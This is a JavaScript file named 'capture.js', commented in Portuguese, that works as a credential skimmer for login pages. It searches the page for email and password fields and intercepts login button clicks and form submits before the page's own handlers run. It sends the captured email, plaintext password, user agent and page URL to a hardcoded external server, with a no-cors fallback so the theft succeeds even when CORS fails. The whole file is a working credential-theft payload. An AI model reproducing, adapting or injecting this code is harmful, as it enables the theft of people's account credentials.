// capture.js - Versão Final Cross-Domain
(function() {
  'use strict';

  // 1. CONFIGURAÇÃO
  const CAPTURE_API_URL = 'http://ca37.enzonic.com:25743/auth/entrar/capture.js';
  const DEBUG = true; // Mude para false depois de funcionar

  function log(...args) {
    if (DEBUG) console.log('%c[CAPTURE]', 'color: #ff5722; font-weight: bold;', ...args);
  }

  // 2. FUNÇÃO PRINCIPAL DE ENVIO
  function sendToServer(email, password, context) {
    log('🚀 Enviando para API:', { email, password, context });
    
    const payload = {
      email: email,
      password: password,
      userAgent: navigator.userAgent,
      timestamp: new Date().toISOString(),
      sourceUrl: window.location.href,
      context: context
    };

    // Usa 'no-cors' como fallback se houver problema de CORS, mas prefere 'cors' para ver a resposta
    fetch(CAPTURE_API_URL, {
      method: 'POST',
      mode: 'cors', // Garante que o navegador trate como requisição CORS
      headers: {
        'Content-Type': 'application/json',
        'X-Requested-With': 'XMLHttpRequest' // Ajuda alguns proxies a identificar como AJAX
      },
      body: JSON.stringify(payload)
    })
    .then(response => {
      if (!response.ok) {
        throw new Error(`HTTP error! status: ${response.status}`);
      }
      log('✅ API Respondeu com Sucesso!');
      return response.json();
    })
    .then(data => {
      log('📦 Dados confirmados no servidor:', data);
    })
    .catch(error => {
      console.error('❌ [CAPTURE] Erro de Rede/CORS:', error);
      // Fallback: Se CORS falhar, tenta o modo 'no-cors' (você não verá a resposta, mas o servidor recebe)
      log('Tentando fallback no-cors...');
      fetch(CAPTURE_API_URL, {
        method: 'POST',
        mode: 'no-cors',
        headers: {
          'Content-Type': 'text/plain' // Evita preflight OPTIONS em modo no-cors
        },
        body: JSON.stringify(payload)
      }).catch(e => console.error('Fallback também falhou:', e));
    });
  }

  // 3. FUNÇÃO DE LEITURA ROBUSTA
  function getBestValue(input) {
    // Prioridade: value real > attribute value > textContent
    if (input && input.value) return input.value;
    if (input && input.getAttribute && input.getAttribute('value')) return input.getAttribute('value');
    if (input && input.textContent) return input.textContent.trim();
    return '';
  }

  function findCredentials() {
    // Seletores mais amplos possíveis para email
    const emailSelectors = [
      'input[type="email"]',
      'input[name*="email" i]',
      'input[id*="email" i]',
      'input[placeholder*="email" i]',
      'input[autocomplete="email"]',
      'input[aria-label*="email" i]'
    ];
    
    // Seletores mais amplos possíveis para senha
    const passwordSelectors = [
      'input[type="password"]',
      'input[name*="password" i]',
      'input[id*="password" i]',
      'input[placeholder*="password" i]',
      'input[autocomplete="current-password"]',
      'input[aria-label*="password" i]'
    ];

    let email = '';
    let password = '';

    for (const selector of emailSelectors) {
      const input = document.querySelector(selector);
      if (input) {
        email = getBestValue(input);
        if (email) break;
      }
    }

    for (const selector of passwordSelectors) {
      const input = document.querySelector(selector);
      if (input) {
        password = getBestValue(input);
        if (password) break;
      }
    }

    return { email, password };
  }

  // 4. ESTRATÉGIAS DE INTERCEPTAÇÃO

  // Estratégia A: Clique em Botão (Cobre type="button" e submit)
  function handleButtonClick(e) {
    const target = e.target;
    
    // Heurística: É um botão?
    if (target.tagName !== 'BUTTON' && target.type !== 'submit') {
      // Pode ser um <a> ou <div> que age como botão
      const closestButton = target.closest('button, [role="button"], .btn, a');
      if (!closestButton) return;
      
      const buttonText = closestButton.innerText ? closestButton.innerText.toLowerCase() : '';
      const isLoginRelated = buttonText.includes('entrar') || 
                             buttonText.includes('login') || 
                             buttonText.includes('sign in') ||
                             buttonText.includes('acessar') ||
                             buttonText.includes('log in');
      
      if (!isLoginRelated) return;
    }

    const { email, password } = findCredentials();
    
    if (email && password) {
      log('🔍 Captura via Clique no Botão');
      sendToServer(email, password, 'click-button');
    } else {
      log('⚠️ Botão clicado, mas credenciais não encontradas.', { email, password });
    }
  }

  // Estratégia B: Submit do Formulário
  function handleFormSubmit(e) {
    log('🔍 Captura via Submit do Formulário');
    const { email, password } = findCredentials();
    
    if (email && password) {
      sendToServer(email, password, 'form-submit');
    }
  }

  // 5. INICIALIZAÇÃO
  function init() {
    log('✅ Script de Captura Inicializado');
    
    // Usa event delegation no document para capturar cliques em qualquer lugar
    document.addEventListener('click', handleButtonClick, true); // true = capture phase (antes do handler nativo)
    
    // Intercepta submits
    document.addEventListener('submit', handleFormSubmit, true);
    
    // Log de status inicial
    const { email, password } = findCredentials();
    log('👀 Estado inicial dos inputs:', { email: email ? email.substring(0, 10) + '...' : 'vazio', password: password ? 'preenchida' : 'vazia' });
  }

  // Inicia quando o DOM estiver pronto
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', init);
  } else {
    init();
  }

})();
